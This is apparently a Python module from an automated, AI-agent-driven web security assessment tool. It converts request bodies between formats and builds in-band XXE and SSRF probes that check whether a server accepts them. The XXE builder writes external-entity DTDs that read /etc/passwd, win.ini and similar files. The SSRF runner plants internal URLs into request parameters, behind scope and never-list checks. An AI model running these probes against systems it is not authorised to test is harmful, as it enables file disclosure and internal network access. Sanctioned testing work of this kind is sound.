"""Transport variants and in-band SSRF / XXE probes (parity j1, gap G4).

Servers often accept more body formats than the client uses. A JSON API whose
framework also binds XML or form bodies is reachable by an XML parser (XXE)
or by form-only filters the JSON path never sees. This module:

* converts a recorded request body between JSON, XML and form-urlencoded
  (a plain mechanical mapping, no payload), and judges whether the server
  accepted a variant: same status class and a response that is not the
  generic parse-error page the server returns for a garbage body;
* builds an in-band XXE triple from an XML document (or a JSON body mapped to
  XML): an entity that reads one allowlisted system file, a control whose
  entity names a file that cannot exist (distinct error oracle), and a plain
  control with no DTD;
* builds an in-band SSRF pair for one URL-carrying parameter: the operator's
  in-scope internal URL, and a control at a ``.invalid`` host (RFC 2606, never
  resolves, so no address is ever involved);
* extracts candidate quotes: text in the attack response that is in neither
  control response nor the request.

Every request goes through ``_http_exchange`` (scope, method policy, request
ceiling). The URL an SSRF payload makes the *server* fetch is checked too
(``ssrf_target_refusal``): it must be in the assessment scope, and never a
cloud-metadata name or address or anything on the never-list, loopback
included. Nothing here confirms a finding: the hunter submits the attack and
control evidence ids with the quotes, and the generic quoted-replay proof
(generic_replay_proof.py) replays them in the verifier.
"""

from __future__ import annotations

import ipaddress
import json
import re
import secrets
from typing import Any, Dict, List, Optional
from urllib.parse import parse_qsl, quote, unquote_plus, urlencode, urlsplit
from xml.sax.saxutils import escape as _xml_escape

MAX_BODY = 16_000
MAX_QUOTES = 3
# Files an in-band XXE may read: world-readable identity files with a stable
# shape. The model cannot name another path.
XXE_FILES = {
    "/etc/passwd": "file:///etc/passwd",
    "/etc/hostname": "file:///etc/hostname",
    "/etc/hosts": "file:///etc/hosts",
    "c:/windows/win.ini": "file:///c:/windows/win.ini",
}
_FORMATS = ("json", "xml", "form", "multipart")
_TAG = re.compile(r"[^A-Za-z0-9_.-]")
_URL_IN_TEXT = re.compile(r"(?i)\b(?:https?|gopher|dict|ftp|file)://[^\s\"'<>&]+")


# -- format detection and conversion -------------------------------------------

def _header(headers: Any, name: str) -> str:
    for key, value in (headers or {}).items() if isinstance(headers, dict) else ():
        if str(key).lower() == name:
            return str(value)
    return ""


def body_format(request: Dict[str, Any]) -> str:
    """json | xml | form | '' from the Content-Type, then the body shape."""
    mime = _header(request.get("headers"), "content-type").split(";", 1)[0].strip().lower()
    body = str(request.get("body") or "").strip()
    if "json" in mime:
        return "json"
    if mime in ("application/xml", "text/xml") or mime.endswith("+xml"):
        return "xml"
    if mime == "application/x-www-form-urlencoded":
        return "form"
    if mime == "multipart/form-data":
        return "multipart"
    if body.startswith(("{", "[")):
        return "json"
    if body.startswith("<"):
        return "xml"
    if body and "=" in body:
        return "form"
    return ""


def parse_body(request: Dict[str, Any]) -> Optional[Dict[str, Any]]:
    """The body as a flat-ish dict, or None when it cannot be mapped."""
    fmt = body_format(request)
    text = str(request.get("body") or "")
    if not text or len(text) > MAX_BODY:
        return None
    if fmt == "json":
        try:
            value = json.loads(text)
        except ValueError:
            return None
        return value if isinstance(value, dict) else None
    if fmt == "form":
        pairs = parse_qsl(text, keep_blank_values=True)
        return dict(pairs) if pairs else None
    if fmt == "multipart":
        return parse_multipart(text, _header(request.get("headers"), "content-type"))
    if fmt == "xml":
        from xml.etree import ElementTree

        if re.search(r"<!\s*(?:DOCTYPE|ENTITY)", text, re.I):
            return None
        try:
            root = ElementTree.fromstring(text)
        except ElementTree.ParseError:
            return None
        return {child.tag: (child.text or "") for child in root} or None
    return None


def _xml_value(value: Any, tag: str) -> str:
    tag = _TAG.sub("_", str(tag)) or "item"
    if tag[0].isdigit() or tag[0] in ".-":
        tag = "f_" + tag
    if isinstance(value, dict):
        inner = "".join(_xml_value(v, k) for k, v in value.items())
    elif isinstance(value, list):
        inner = "".join(_xml_value(v, "item") for v in value)
    elif value is None:
        inner = ""
    elif isinstance(value, bool):
        inner = "true" if value else "false"
    else:
        inner = _xml_escape(str(value))
    return f"<{tag}>{inner}</{tag}>"


def to_xml(data: Dict[str, Any], root: str = "root") -> str:
    return '<?xml version="1.0" encoding="UTF-8"?>' + _xml_value(data, root)


def to_form(data: Dict[str, Any]) -> str:
    pairs = []
    for key, value in data.items():
        if isinstance(value, (dict, list)):
            value = json.dumps(value, separators=(",", ":"))
        elif isinstance(value, bool):
            value = "true" if value else "false"
        elif value is None:
            value = ""
        pairs.append((str(key), str(value)))
    return urlencode(pairs, quote_via=quote)


def to_json(data: Dict[str, Any]) -> str:
    return json.dumps(data, separators=(",", ":"))


_BOUNDARY = re.compile(r'boundary="?([^";,]{1,70})"?', re.I)
_PART_NAME = re.compile(r'(?i)content-disposition:\s*form-data;[^\r\n]*?\bname="([^"]{1,100})"')
_FILE_PART = re.compile(r'(?i)content-disposition:[^\r\n]*\bfilename=')


def parse_multipart(text: str, content_type: str) -> Optional[Dict[str, Any]]:
    """Simple text fields of a multipart/form-data body; None when a file part is present.

    File parts are not mapped: re-encoding an upload as JSON or form would
    change what is being tested.
    """
    match = _BOUNDARY.search(content_type or "")
    if not match:
        first = (text or "").lstrip().split("\n", 1)[0].strip()
        if not first.startswith("--") or len(first) < 4:
            return None
        boundary = first[2:]
    else:
        boundary = match.group(1)
    fields: Dict[str, Any] = {}
    for part in (text or "").split("--" + boundary)[1:]:
        if part.startswith("--"):
            break
        head, sep, value = part.lstrip("\r\n").partition("\r\n\r\n")
        if not sep:
            head, sep, value = part.lstrip("\n").partition("\n\n")
        if not sep:
            continue
        if _FILE_PART.search(head):
            return None
        name = _PART_NAME.search(head)
        if not name:
            continue
        fields[name.group(1)] = value[:-2] if value.endswith("\r\n") else value.rstrip("\n")
    return fields or None


def multipart_boundary() -> str:
    return "----prowl" + secrets.token_hex(8)


def to_multipart(data: Dict[str, Any], boundary: str = "") -> str:
    """Each top-level field as one text part (nested values as JSON text)."""
    boundary = boundary or multipart_boundary()
    lines: List[str] = []
    for key, value in data.items():
        if isinstance(value, (dict, list)):
            value = json.dumps(value, separators=(",", ":"))
        elif isinstance(value, bool):
            value = "true" if value else "false"
        elif value is None:
            value = ""
        name = str(key).replace('"', "%22").replace("\r", "").replace("\n", "")
        lines += ["--" + boundary, f'Content-Disposition: form-data; name="{name}"', "", str(value)]
    lines.append("--" + boundary + "--")
    return "\r\n".join(lines) + "\r\n"


_MIME = {"json": "application/json", "xml": "application/xml",
         "form": "application/x-www-form-urlencoded", "multipart": "multipart/form-data"}
_RENDER = {"json": to_json, "xml": to_xml, "form": to_form}


def _render(fmt: str, data: Dict[str, Any]) -> tuple:
    """(body, content-type) for one format."""
    if fmt == "multipart":
        boundary = multipart_boundary()
        return to_multipart(data, boundary), f"{_MIME[fmt]}; boundary={boundary}"
    return _RENDER[fmt](data), _MIME[fmt]


def variant_requests(request: Dict[str, Any], formats: List[str]) -> List[Dict[str, Any]]:
    """The request re-encoded in each other requested format (same fields)."""
    source = body_format(request)
    data = parse_body(request)
    if data is None or str(request.get("method") or "").upper() not in ("POST", "PUT", "PATCH"):
        return []
    out = []
    for fmt in formats:
        if fmt not in _FORMATS or fmt == source:
            continue
        headers = {k: v for k, v in (request.get("headers") or {}).items()
                   if str(k).lower() not in ("content-type", "content-length")}
        body, headers["Content-Type"] = _render(fmt, data)
        out.append({"format": fmt, "method": str(request["method"]).upper(),
                    "url": str(request["url"]), "headers": headers, "body": body})
    return out


def garbage_request(request: Dict[str, Any], fmt: str) -> Dict[str, Any]:
    """A body of the same type that no parser maps to the fields (the reject page)."""
    headers = {k: v for k, v in (request.get("headers") or {}).items()
               if str(k).lower() not in ("content-type", "content-length")}
    if fmt == "multipart":
        body, headers["Content-Type"] = _render(fmt, {"prowl_unmapped": "1"})
    else:
        body = {"xml": "<prowl_unmapped/>", "json": '{"prowl_unmapped":1}',
                "form": "prowl_unmapped=1"}[fmt]
        headers["Content-Type"] = _MIME[fmt]
    return {"method": str(request["method"]).upper(), "url": str(request["url"]),
            "headers": headers, "body": body}


def _status_class(status: Any) -> int:
    try:
        return int(status) // 100
    except (TypeError, ValueError):
        return 0


def _norm(text: Any) -> str:
    return " ".join(str(text or "").split())


def accepted(baseline: Dict[str, Any], variant: Dict[str, Any],
             garbage: Optional[Dict[str, Any]] = None) -> bool:
    """The server treated the variant like the original body.

    Same status class as the baseline, a 2xx, and a response different from
    the one a body of the same type with no known fields gets (otherwise the
    server is answering every body alike and "accepted" means nothing).
    """
    if _status_class(variant.get("status")) != 2 or (
            _status_class(variant.get("status")) != _status_class(baseline.get("status"))):
        return False
    if garbage is not None and _status_class(garbage.get("status")) == 2 and (
            _norm(garbage.get("body")) == _norm(variant.get("body"))):
        return False
    return True


# -- in-band XXE ----------------------------------------------------------------

def xxe_documents(request: Dict[str, Any], file_path: str,
                  entity: str = "prowl") -> Optional[Dict[str, str]]:
    """attack / missing / plain XML bodies, or None when this request cannot carry one.

    ``entity`` names the external entity (v3: a fresh name per probe, so a
    verifier's re-send is distinguishable from the hunter's)."""
    if not re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]{0,40}", entity or ""):
        return None
    system = XXE_FILES.get(str(file_path or "").strip().lower())
    data = parse_body(request)
    if not system or not data:
        return None
    leaf = next((k for k, v in data.items() if not isinstance(v, (dict, list))), None)
    if leaf is None:
        return None
    marker = "prowlent" + secrets.token_hex(3)
    missing = f"file:///prowl-absent-{secrets.token_hex(6)}"

    def document(system_id: Optional[str]) -> str:
        body = dict(data)
        body[leaf] = marker
        xml = to_xml(body)
        if system_id is None:
            return xml.replace(marker, "prowlplain")
        dtd = f'<!DOCTYPE root [<!ENTITY {entity} SYSTEM "{system_id}">]>'
        xml = xml.replace("?>", "?>" + dtd, 1)
        return xml.replace(marker, f"&{entity};")

    return {"attack": document(system), "missing": document(missing),
            "plain": document(None), "field": str(leaf), "system_id": system,
            "entity": entity, "plain_marker": "prowlplain"}


# -- in-band SSRF ---------------------------------------------------------------

def ssrf_target_refusal(url: str, manager: Any = None) -> Optional[str]:
    """Why the server must not be made to fetch ``url``, or None.

    Never: a cloud-metadata name or address, anything on the never-list
    (loopback, link-local, multicast ...), or ``localhost``. With a manager,
    the host must also be in the assessment scope.
    """
    from app.services import never_list

    try:
        parts = urlsplit(str(url or "").strip())
    except ValueError:
        return "unparseable URL"
    if parts.scheme not in ("http", "https") or not parts.hostname:
        return "only absolute http(s) URLs may be planted"
    host = parts.hostname.lower().rstrip(".")
    if never_list.is_metadata_name(host):
        return "cloud metadata name"
    if host == "localhost" or host.endswith(".localhost"):
        return "loopback name"
    ip = never_list.parse_ip(host)
    if ip is None:
        try:
            # Decimal / hex / octal IPv4 spellings resolve to an address too.
            ip = ipaddress.ip_address(int(host, 0)) if re.fullmatch(r"(?:0x[0-9a-f]+|\d+)", host) else None
        except ValueError:
            ip = None
    if ip is not None:
        why = never_list.never_reason(ip, loopback=True)
        if why:
            return why
    if manager is not None:
        from app.services.agent.assessment_scope import assert_url_in_scope

        try:
            assert_url_in_scope(manager, url)
        except ValueError as exc:
            return str(exc)[:200]
    return None


def embedded_urls(request: Dict[str, Any]) -> List[str]:
    """URLs a request carries in its query, body or headers (decoded)."""
    text = "\n".join([unquote_plus(str(request.get("url") or "").split("?", 1)[-1])
                      if "?" in str(request.get("url") or "") else "",
                      unquote_plus(str(request.get("body") or "")),
                      "\n".join(str(v) for v in (request.get("headers") or {}).values())])
    return list(dict.fromkeys(_URL_IN_TEXT.findall(text)))


def embedded_refusal(request: Dict[str, Any], manager: Any = None) -> Optional[str]:
    """First reason any planted URL in the request may not be fetched, or None.

    ``.invalid`` hosts (the SSRF control) are always allowed: they never resolve.
    """
    for url in embedded_urls(request):
        try:
            host = (urlsplit(url).hostname or "").lower()
        except ValueError:
            return "unparseable planted URL"
        if host.endswith(".invalid"):
            continue
        if url.lower().startswith("file://"):
            continue  # an XXE system id, not a network fetch
        why = ssrf_target_refusal(url, manager)
        if why:
            return f"{url[:120]}: {why}"
    return None


def control_url() -> str:
    return f"http://prowl-{secrets.token_hex(5)}.invalid/"


def set_parameter(request: Dict[str, Any], location: str, name: str, value: str) -> Dict[str, Any]:
    from app.services.agent.request_mutate import apply_one_mutation

    _baseline, mutant = apply_one_mutation(request, location=location, field=name, value=value)
    return mutant


# -- quotes ---------------------------------------------------------------------

_SPLIT = re.compile(r"[\r\n]+|<[^>]{0,200}>")


def distinct_quotes(attack_body: str, control_bodies: List[str], request_text: str,
                    limit: int = MAX_QUOTES) -> List[str]:
    """Segments of the attack response in no control response and not in the request."""
    controls = [_norm(b) for b in control_bodies]
    sent = _norm(unquote_plus(request_text or ""))
    found: List[str] = []
    for raw in _SPLIT.split(attack_body or ""):
        segment = _norm(raw)
        if not 8 <= len(segment) <= 200 or not re.search(r"[A-Za-z0-9]{3}", segment):
            continue
        if segment in sent or any(segment in c for c in controls) or segment in found:
            continue
        found.append(segment)
        if len(found) >= limit:
            break
    return found


_XML_ERRORS = re.compile(
    r"(?i)(?:failed to load external entity|no such file or directory|"
    r"FileNotFoundException|could not open|external entity|DOCTYPE is (?:not allowed|disallowed)|"
    r"SAXParseException|entity [\"']?\w+[\"']? not defined|XML parsing error)")


def error_oracle(attack_body: str, missing_body: str) -> Optional[Dict[str, str]]:
    """Distinct parser errors for an existing vs. a missing file (an existence oracle)."""
    a = _XML_ERRORS.search(attack_body or "")
    m = _XML_ERRORS.search(missing_body or "")
    if m and (not a or a.group(0) != m.group(0)):
        return {"existing_file": a.group(0) if a else "", "missing_file": m.group(0)}
    return None


# -- runners (called by the thin tool wrappers in tools.py) ------------------------

def _resolve(manager: Any, sample_ref: str) -> Optional[Dict[str, Any]]:
    from app.services.agent.request_mutate import normalize_sample

    ref = str(sample_ref or "").strip()
    sample = (getattr(manager, "_sample_refs", None) or {}).get(ref)
    if not isinstance(sample, dict):
        sample = manager._sample_from_evidence(ref)
    if not isinstance(sample, dict):
        return None
    request = normalize_sample(sample)
    request["headers"] = {k: v for k, v in request["headers"].items()
                          if str(k).lower() not in ("cookie", "authorization", "content-length", "host")}
    return request if request.get("url") else None


async def _send(manager: Any, request: Dict[str, Any], identity: Optional[str],
                hypothesis_id: str = "") -> Dict[str, Any]:
    anonymous = identity in (None, "", "anonymous")
    # v2: the exchange carries the hypothesis it is evidence for, so the
    # executor can back that hypothesis's verdict with it.
    result = await manager._http_exchange(
        method=request["method"], url=request["url"], headers=request.get("headers"),
        body=request.get("body"), identity=None if anonymous else identity,
        use_auth_session=not anonymous, follow_redirects=False, map_traffic=False,
        hypothesis_id=str(hypothesis_id or ""))
    response = result.get("response") or {}
    return {"evidence_id": str(result.get("evidence_id") or ""),
            "status": response.get("status"), "body": str(result.get("_body_text") or "")}


def _request_text(request: Dict[str, Any]) -> str:
    return str(request.get("url") or "") + "\n" + str(request.get("body") or "")


async def run_transport_variants(manager: Any, sample_ref: str, formats: List[str],
                                 identity: Optional[str] = None,
                                 hypothesis_id: str = "") -> Dict[str, Any]:
    request = _resolve(manager, sample_ref)
    if request is None:
        return {"ok": False, "error": "sample_ref not found: use list_captured_requests or an evidence_id"}
    variants = variant_requests(request, formats)
    if not variants:
        return {"ok": False, "error": ("Needs a recorded POST/PUT/PATCH with a JSON object, "
                                       "simple XML or form body")}
    try:
        baseline = await _send(manager, request, identity, hypothesis_id)
        rows = []
        xml_sent: Optional[Dict[str, Any]] = None
        for variant in variants:
            sent = await _send(manager, variant, identity, hypothesis_id)
            garbage = await _send(manager, garbage_request(request, variant["format"]), identity,
                                  hypothesis_id)
            ok = accepted(baseline, sent, garbage)
            rows.append({"format": variant["format"], "status": sent["status"],
                         "evidence_id": sent["evidence_id"],
                         "garbage_evidence_id": garbage["evidence_id"],
                         "accepted": ok})
            if ok and variant["format"] == "xml":
                xml_sent = {**variant, "status": sent["status"], "response_body": sent["body"]}
    except ValueError as exc:
        return {"ok": False, "error": str(exc)[:300]}
    hint = []
    xml_cell: Dict[str, Any] = {}
    if xml_sent is not None:
        hint.append("The server parses XML here: run inband_xxe_probe on this sample_ref.")
        xml_cell = seed_xml_document_cell(manager, xml_sent, identity)
        if xml_cell.get("coverage_cell_id"):
            hint.append(f"A body_xml:document xxe cell ({xml_cell['coverage_cell_id']}) now "
                        "carries this XML variant for the leased XML entity lane.")
    if any(r["accepted"] and r["format"] == "form" for r in rows):
        hint.append("Form bodies are accepted: re-test filters, CSRF and type juggling on the form path.")
    if any(r["accepted"] and r["format"] == "multipart" for r in rows):
        hint.append("Multipart bodies are accepted: input filters and size limits often differ on "
                    "the multipart parser; re-test injection and mass assignment there.")
    out = {"ok": True, "source_format": body_format(request), "baseline_status": baseline["status"],
           "baseline_evidence_id": baseline["evidence_id"], "variants": rows,
           "next": " ".join(hint) or "No variant was accepted; record this negative."}
    if xml_cell:
        out["xml_document_cell"] = xml_cell
    return out


def seed_xml_document_cell(manager: Any, variant: Dict[str, Any],
                           identity: Optional[str]) -> Dict[str, Any]:
    """Turn an accepted XML POST variant into a ``body_xml:document`` xxe cell.

    The variant is stored the way an execution-owned capture is (private
    request bytes, value-free public summary), so ``scoped_xml_entity_assigned``
    can lease and test it exactly as it does a browser-observed XML POST. Its
    own gates still apply: the scoped origin, approved replay of the path, the
    allowed techniques and the OOB setting. Returns ``{}`` when the run has no
    scoped origin for the URL (the lane could not use the capture anyway).
    """
    if str(variant.get("method") or "").upper() != "POST":
        return {"skipped": "the XML entity lane tests POST requests only"}
    from app.services.agent.coverage_cells import seed_parameter_coverage_cells
    from app.services.agent.engagement_brain import engagement_brain_from_dict
    from app.services.agent.evidence_store import evidence_store, verification_run
    from app.services.agent.private_capture_store import persist_capture
    from app.services.agent.scoped_assessment import browser_traffic

    url = str(variant.get("url") or "")
    who = identity or "anonymous"
    try:
        allowed = manager._scoped_origin(url)
        public, private = browser_traffic.package_exchange(
            url=url, expected_origin=allowed, action_ref="transport_variant",
            method="POST", resource_type="fetch", status=int(variant.get("status") or 0),
            content_type="", request_body=str(variant.get("body") or "").encode(),
            response_body=str(variant.get("response_body") or "").encode()[:200_000],
            request_content_type="application/xml",
        )
    except (AttributeError, TypeError, ValueError) as exc:
        return {"skipped": f"no scoped capture: {str(exc)[:160]}"}
    store = evidence_store(manager)
    artifact_id = store.record("scoped_browser_exchange", public, target=allowed + public["path"],
                               identity=who)
    current = verification_run.get()
    row = {"identity": who, "private": private, "public": public,
           "verifier_run_id": current.id if current else None}
    private_store = dict(getattr(manager, "_scoped_browser_exchanges", None) or {})
    private_store[artifact_id] = row
    try:
        persist_capture(store.namespace, artifact_id, row)
    except Exception:  # pragma: no cover - persistence is best effort, memory copy stays
        pass
    manager._scoped_browser_exchanges = private_store
    parts = urlsplit(url)
    brain = engagement_brain_from_dict(getattr(manager, "_engagement_brain", None))
    # v2: an accepted XML variant is evidence for the XXE class. Open one
    # server_injection hypothesis for the path (the lane the cell routes to),
    # before the cell, so the cell links to it and the work is a graph node.
    hypothesis_id = _seed_xxe_hypothesis(brain, url, parts.path or "/")
    seed_parameter_coverage_cells(brain, [{
        "testable": True, "method": "POST", "path": parts.path or "/",
        "host": (parts.hostname or "").lower() + (f":{parts.port}" if parts.port else ""),
        "identity": who, "location": "body_xml", "name": "document",
        "source": "browser_traffic", "artifact_id": artifact_id,
    }])
    cell = next((c for c in brain.coverage_cells
                 if c.get("parameter") == "body_xml:document" and c.get("test_type") == "xxe"
                 and c.get("path") == (parts.path or "/") and c.get("method") == "POST"
                 and c.get("identity") == who), None)
    if cell is None:
        return {"skipped": "coverage ledger full"}
    if not cell.get("capture_id"):
        cell["capture_id"] = artifact_id
    cell.setdefault("synthetic_source", "transport_variant")
    if cell.get("status") in {"untested", "inconclusive"} and not cell.get("lease_id"):
        # Observed acceptance of XML is evidence, not a name match: rank it
        # with the other evidence-opened cells.
        cell["priority_rank"] = 0
        if hypothesis_id and not cell.get("hypothesis_id"):
            cell["hypothesis_id"] = hypothesis_id
    manager._engagement_brain = brain.to_dict()
    return {"coverage_cell_id": cell["id"], "capture_id": cell["capture_id"],
            "status": cell.get("status")}


def _seed_xxe_hypothesis(brain: Any, url: str, path: str) -> str:
    """One open ``server_injection`` XXE hypothesis per XML-accepting path."""
    from app.services.agent.engagement_brain import Hypothesis, _hyp_id
    from app.services.agent.vulnerability_catalog import specialist_for_class

    hid = _hyp_id(str(getattr(brain, "target", "") or ""), "xml_variant", "xxe", path)
    if any(getattr(h, "id", "") == hid for h in getattr(brain, "hypotheses", None) or []):
        return hid
    brain.hypotheses.append(Hypothesis(
        id=hid,
        title=f"XML external entities on POST {path}",
        assumption="The endpoint accepted the same request re-encoded as XML; its parser "
                   "may resolve external entities",
        test="inband_xxe_probe on the recorded request (allowlisted file, missing-file and "
             "no-DTD controls), or scoped_xml_entity_assigned on the leased capture",
        pass_criteria="A line of the allowlisted file appears only in the entity response",
        kill_criteria="DTDs refused, or no file content beyond the controls",
        specialist=specialist_for_class("xxe"),
        priority="high",
        target=url,
        source="runtime",
        parameter="body_xml:document",
        cwe_ids=["CWE-611"],
    ))
    return hid


def _submit_hint(cls: str, attack_id: str, control_id: str, quotes: List[str]) -> str:
    if not quotes:
        return ("No text unique to the attack response: a lead only. Record it; do not submit "
                "a confirmed-class claim.")
    return (f"Submit with vulnerability_class={cls}, evidence_ids=[{attack_id!r}, {control_id!r}], "
            f"control_evidence_id={control_id!r}, proof_quotes={quotes!r}. The verifier replays "
            "both and needs the quotes in the attack response only.")


async def run_inband_xxe(manager: Any, sample_ref: str, file_path: str,
                         identity: Optional[str] = None,
                         hypothesis_id: str = "") -> Dict[str, Any]:
    request = _resolve(manager, sample_ref)
    if request is None:
        return {"ok": False, "error": "sample_ref not found"}
    if str(file_path or "").strip().lower() not in XXE_FILES:
        return {"ok": False, "error": f"file_path must be one of {sorted(XXE_FILES)}"}
    # v3: a fresh entity name per probe (the receipt records it; the verifier
    # must declare a different one).
    docs = xxe_documents(request, file_path, entity="prowl" + secrets.token_hex(3))
    if docs is None:
        return {"ok": False, "error": "This request body cannot be mapped to an XML document"}
    headers = {k: v for k, v in (request.get("headers") or {}).items()
               if str(k).lower() not in ("content-type", "content-length")}
    headers["Content-Type"] = "application/xml"
    base = {"method": str(request["method"]).upper(), "url": request["url"], "headers": headers}
    try:
        attack = await _send(manager, {**base, "body": docs["attack"]}, identity, hypothesis_id)
        missing = await _send(manager, {**base, "body": docs["missing"]}, identity, hypothesis_id)
        plain = await _send(manager, {**base, "body": docs["plain"]}, identity, hypothesis_id)
    except ValueError as exc:
        return {"ok": False, "error": str(exc)[:300]}
    quotes = distinct_quotes(attack["body"], [missing["body"], plain["body"]], docs["attack"])
    # v3: the attack and the no-DTD control as an xxe_inband_probe receipt
    # (inband_xxe_proof.py); a confirmed receipt is the hunter half of the
    # xxe_inband_file proof the scripted verifier repeats with a fresh entity.
    receipt: Dict[str, Any] = {}
    from app.services.agent.inband_xxe_proof import enabled as _receipt_on, record_receipt

    if _receipt_on():
        receipt = record_receipt(
            manager, request=base, file_path=file_path, entity=docs["entity"], attack=attack,
            control=plain, missing=missing, identity=identity,
            plain_marker=docs["plain_marker"], hypothesis_id=hypothesis_id)
    hint = _submit_hint("xxe", attack["evidence_id"], plain["evidence_id"], quotes)
    if receipt.get("proof_confirmed"):
        hint = (f"File read confirmed by its signature. Submit vulnerability_class=xxe, "
                f"target={request['url']!r}, evidence_ids=[{receipt['receipt_id']!r}]; the "
                "verifier re-sends it with a fresh entity and a fresh no-DTD control.")
    return {"ok": True, "file": file_path, "field": docs["field"],
            "attack_evidence_id": attack["evidence_id"],
            "missing_file_evidence_id": missing["evidence_id"],
            "plain_evidence_id": plain["evidence_id"],
            "statuses": {"attack": attack["status"], "missing": missing["status"],
                         "plain": plain["status"]},
            "reflected_quotes": quotes,
            "error_oracle": error_oracle(attack["body"], missing["body"]),
            # One row per exchange, in the shape the executor reads receipts from.
            "receipts": [{"role": role, "evidence_id": row["evidence_id"]}
                         for role, row in (("attack", attack), ("missing_file", missing),
                                           ("no_dtd", plain))],
            **({"receipt_id": receipt["receipt_id"],
                "proof_confirmed": bool(receipt.get("proof_confirmed")),
                "proof_reason": receipt.get("reason") or ""} if receipt.get("receipt_id") else {}),
            "next": hint}


async def run_inband_ssrf(manager: Any, sample_ref: str, location: str, parameter: str,
                          internal_url: str, identity: Optional[str] = None,
                          hypothesis_id: str = "") -> Dict[str, Any]:
    why = ssrf_target_refusal(internal_url, manager)
    if why:
        return {"ok": False, "error": "internal_url refused", "reason": why}
    request = _resolve(manager, sample_ref)
    if request is None:
        return {"ok": False, "error": "sample_ref not found"}
    try:
        attack_req = set_parameter(request, location, parameter, internal_url)
        control_req = set_parameter(request, location, parameter, control_url())
    except ValueError as exc:
        return {"ok": False, "error": str(exc)[:200]}
    if embedded_refusal(attack_req, manager):
        return {"ok": False, "error": "The request already plants a refused URL",
                "reason": embedded_refusal(attack_req, manager)}
    try:
        attacks = [await _send(manager, attack_req, identity, hypothesis_id) for _ in range(2)]
        controls = [await _send(manager, control_req, identity, hypothesis_id)
                    for _ in range(2)]
    except ValueError as exc:
        return {"ok": False, "error": str(exc)[:300]}
    first = distinct_quotes(attacks[0]["body"], [c["body"] for c in controls],
                            _request_text(attack_req))
    quotes = [q for q in first if _norm(q) in _norm(attacks[1]["body"])]
    return {"ok": True, "internal_url": internal_url, "parameter": f"{location}:{parameter}",
            "attack_evidence_ids": [a["evidence_id"] for a in attacks],
            "control_evidence_ids": [c["evidence_id"] for c in controls],
            "statuses": {"attack": [a["status"] for a in attacks],
                         "control": [c["status"] for c in controls]},
            "reflected_quotes": quotes,
            "error_oracle": (attacks[0]["status"] != controls[0]["status"]
                             and attacks[1]["status"] == attacks[0]["status"]
                             and controls[1]["status"] == controls[0]["status"]),
            "next": _submit_hint("ssrf", attacks[0]["evidence_id"], controls[0]["evidence_id"], quotes)}
